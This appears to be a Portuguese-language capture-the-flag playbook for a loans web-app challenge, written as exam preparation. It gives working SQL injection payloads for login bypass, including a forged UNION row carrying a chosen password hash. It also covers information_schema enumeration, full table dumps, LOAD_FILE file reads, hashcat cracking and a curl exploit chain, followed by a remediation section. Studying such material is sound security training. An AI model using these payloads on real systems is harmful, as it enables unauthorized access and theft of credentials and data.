# mt3 — Dinastia Loans: user enumeration → SQLi no login → UNION na pesquisa → dump de tudo

> Playbook reconstruído a partir do write-up de um colega (chegou às colunas de `employees` mas
> não fez o dump). Réplica para treinar: [../lab/mt3_loans.py](../lab/mt3_loans.py) (SQLite,
> adivinhada — o real parece MySQL/MariaDB).

| | |
|---|---|
| Tipo | sqli / web |
| Alvo | `http://mt3.chal.deti:8078` |
| CWEs dados | CWE-89 (SQL Injection), CWE-204 (Observable Response Discrepancy) |
| Dificuldade | medium (0 solves) |
| Flag | não obtida pelo colega |

## TL;DR (para o exame)

Login diz "Unknown user." vs "Bad password." → `manager` existe. O campo Account é injetável: entrar
(com `manager' -- -` se a password estiver na query; senão **forjar a linha com UNION** e uma
password minha). Na "Loan search" (`LIKE '%q%'`, 4 colunas): `zzz' UNION SELECT …-- -` →
`information_schema` → tabelas `employees`, `notes`, `loans` → **dump de todas** (`union_dump.py
--dump-all`). Se a flag não estiver nos dados: entrar com o `role` certo e abrir "Approvals".

## Como reconhecer

- CWE-204 = respostas diferentes que revelam algo → enumeração de utilizadores no login.
- CWE-89 + um login + uma caixa de pesquisa "partial matches are fine" (= `LIKE '%…%'`).
- Menu com "Approvals · manager" = há páginas por **papel** (role) → a coluna `role` importa.

## Como confirmar (é vulnerável?)

| Envia | Vês | Conclusão |
|---|---|---|
| Account `admin` / pw `x` | "Unknown user." | não existe |
| Account `manager` / pw `x` | "Bad password." | existe → enumeração confirmada (CWE-204) |
| Account `zzz'` | 500 / erro / mensagem diferente | o `'` partiu o SQL → injetável |
| Account `zzz' OR '1'='1` | "Bad password." (já não "Unknown user.") | a condição injetada devolveu uma linha → SQLi confirmada |
| Account `manager' -- -` | entra → password estava no SQL; **"Bad password."** → a password é verificada no código | escolhe o caminho abaixo |
| Pesquisa `%' -- -` | **todas** as linhas | estás dentro do `LIKE` → injetável |
| Pesquisa `zzz' ORDER BY 4-- -` / `ORDER BY 5-- -` | normal / erro | 4 colunas |
| Pesquisa `zzz' UNION SELECT 'c1','c2','c3','c4'-- -` | `c1..c4` numa linha da tabela | colunas visíveis |
| Pesquisa `zzz' UNION SELECT 1,@@version,3,4-- -` | `10.x-MariaDB` / `8.x` | MySQL/MariaDB (se der erro: `version()` → Postgres) |

(O screenshot do colega mostra "Bad password." com `manager' -- -` — provavelmente é o caso
"password verificada no código"; ele diz que entrou, por isso testa os dois.)

## Passo a passo

1. **Enumerar** (opcional, mas dá nomes e papéis): `python scripts/auth/user_enum.py …` ou à mão
   com `admin`, `manager`, `director`, `approver`, `teller`, nomes do site.
2. **Entrar**:
   - a) `manager' -- -` + qualquer password → se entrar, segue.
   - b) Se "Bad password.": a query é `SELECT uid,name,password_hash,role FROM employees WHERE name='<u>'`
     (4 colunas, as que o colega viu). Forjar uma linha com hash de uma password minha:
     ```bash
     python -c "import hashlib;print(hashlib.md5(b'pw').hexdigest())"      # tipo: ver o tamanho do hash real (passo 4)
     # Account:  zzz' UNION SELECT 1,'manager','<hash de pw>','manager'-- -
     # Password: pw
     ```
     Sem saber o algoritmo: tenta MD5 (32 hex), SHA1 (40), SHA256 (64) — ou primeiro faz o dump de
     `employees` pela pesquisa (se a pesquisa não exigir login) e vê o tamanho.
3. **Pesquisa → UNION** (`LIKE`, começar com `zzz'` para a query original não devolver nada; a tua
   linha aparece no **fim** se usares `'`):
   ```
   zzz' UNION SELECT 1,GROUP_CONCAT(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -
   zzz' UNION SELECT 1,GROUP_CONCAT(table_name,'.',column_name SEPARATOR ' '),3,4 FROM information_schema.columns WHERE table_schema=database()-- -
   ```
4. **Dump de tudo** — foi aqui que o colega parou. Uma tabela de cada vez, todas:
   ```
   zzz' UNION SELECT 1,GROUP_CONCAT(CONCAT_WS('|',uid,name,password_hash,role) SEPARATOR ' ;; '),3,4 FROM employees-- -
   zzz' UNION SELECT 1,GROUP_CONCAT(column_name),3,4 FROM information_schema.columns WHERE table_name='notes'-- -
   zzz' UNION SELECT 1,GROUP_CONCAT(CONCAT_WS('|',<colunas de notes>) SEPARATOR ' ;; '),3,4 FROM notes-- -
   zzz' UNION SELECT 1,GROUP_CONCAT(schema_name),3,4 FROM information_schema.schemata-- -      (outras DBs?)
   zzz' UNION SELECT 1,LOAD_FILE('/flag/flag'),3,4-- -                                        (se tiver FILE)
   ```
   Ou tudo de uma vez:
   ```bash
   python scripts/sqli/union_dump.py "$T/search?q={}" --prefix "zzz'" --comment "-- -" --dbms mysql --dump-all -c "session=<cookie>"
   ```
   (o nome do parâmetro/rota: F12 → Network ao pesquisar; cookie de sessão de depois do login.)
5. **A flag não está nos dados?** Está atrás de um papel: vê os `role` em `employees` (ex.
   `director`, `approver`) e as `notes` com visibilidade por papel. Entra com esse papel
   (forjar a linha do passo 2b com `role` = esse valor, ou crackar o hash:
   `hashcat -m 0 hash.txt rockyou.txt`) e abre "Approvals" e as outras páginas.

## Payload / exploit final

```bash
export T=http://mt3.chal.deti:8078
H=$(python -c "import hashlib;print(hashlib.md5(b'pw').hexdigest())")
curl -s -c cj --data-urlencode "account=zzz' UNION SELECT 1,'manager','$H','manager'-- -" -d password=pw $T/login -o /dev/null -w '%{http_code} %{redirect_url}\n'
# (se 'manager'' -- -' já entrar: curl -s -c cj --data-urlencode "account=manager' -- -" -d password=x $T/login)
python scripts/sqli/union_dump.py "$T/search?q={}" --prefix "zzz'" --comment "-- -" --dbms mysql --dump-all -c "session=$(awk '/session/{print $NF}' cj)"
```
(Os nomes `account`/`password`/`/login`/`/search?q=` vêm da réplica — confirmar no F12.)

## Porque funciona

O login e a pesquisa concatenam o input na query. No login, as mensagens diferentes dizem se o
utilizador existe, e a aspa permite devolver uma linha à escolha (incluindo um hash que conheço). Na
pesquisa, a página imprime as linhas da query, por isso um `UNION SELECT` imprime qualquer tabela.

## Correção

Queries parametrizadas nos dois sítios; mensagem de login genérica ("Invalid credentials");
hashes lentos com salt (bcrypt/Argon2); utilizador da BD com privilégios mínimos (sem
`information_schema` alheio, sem `FILE`).

## Becos sem saída / notas

- O colega enumerou `employees` (uid, name, password_hash, role) e viu `notes` e `loans`, mas não
  fez o dump: **quando tens tabelas e colunas, o resto é mecânico — faz todas as tabelas.**
- `' UNION …` sem `zzz` → aparecem todos os empréstimos primeiro e a tua linha está no fim.
- `GROUP_CONCAT` corta a 1024 caracteres → paginar com `LIMIT n,1` (o script faz isto).
- "Approvals · manager" vazia para o colega: talvez precise de outro papel (passo 5).

## Segundo write-up (outro colega, também sem flag)

Log cru: [evidence/logs/mt3-loans.md](../evidence/logs/mt3-loans.md), screenshot:
[mt3-union-4-columns.png](../evidence/screenshots/mt3-union-4-columns.png). Acrescenta:

- Mensagens: `aaaa` → "invalid user", `manager` → "bad password" (CWE-204, igual).
- **`manager' -- #` entrou** (o espaço depois de `--` e o `#` cobrem os dois estilos de comentário
  MySQL). Ou seja, neste aluno a password estava na query: tenta sempre o ramo a) antes de forjar.
- Na pesquisa, `aa' UNION SELECT 1, 'AAA', 'BBB', 'CCC'  -- #` → uma linha `1 | AAA | BBB | CCC`:
  **4 colunas**, a 1.ª é o `#`, as **2–4 aparecem** (Customer / Branch / Status).
- `… FROM sqlite_master …` dá erro mesmo sem typos → **não é SQLite** (bate com MariaDB). Não
  adivinhar o catálogo: `@@version` primeiro, depois `information_schema`.
- O `vault` era um palpite dele (tabela do `sqli3` de treino), não um resultado. Os nomes reais vêm
  do passo `information_schema.tables` (o primeiro colega viu `employees`, `notes`, `loans`).

## Notas relacionadas

- [user-enumeration](../../../03-auth/user-enumeration.md) · [auth-bypass](../../../06-sqli/auth-bypass.md) ("Bad password." mesmo com SQLi)
- [union-based](../../../06-sqli/union-based.md) (LIKE + dump de tudo) · [detection](../../../06-sqli/detection.md) · [hashcat-john](../../../tools/hashcat-john.md)
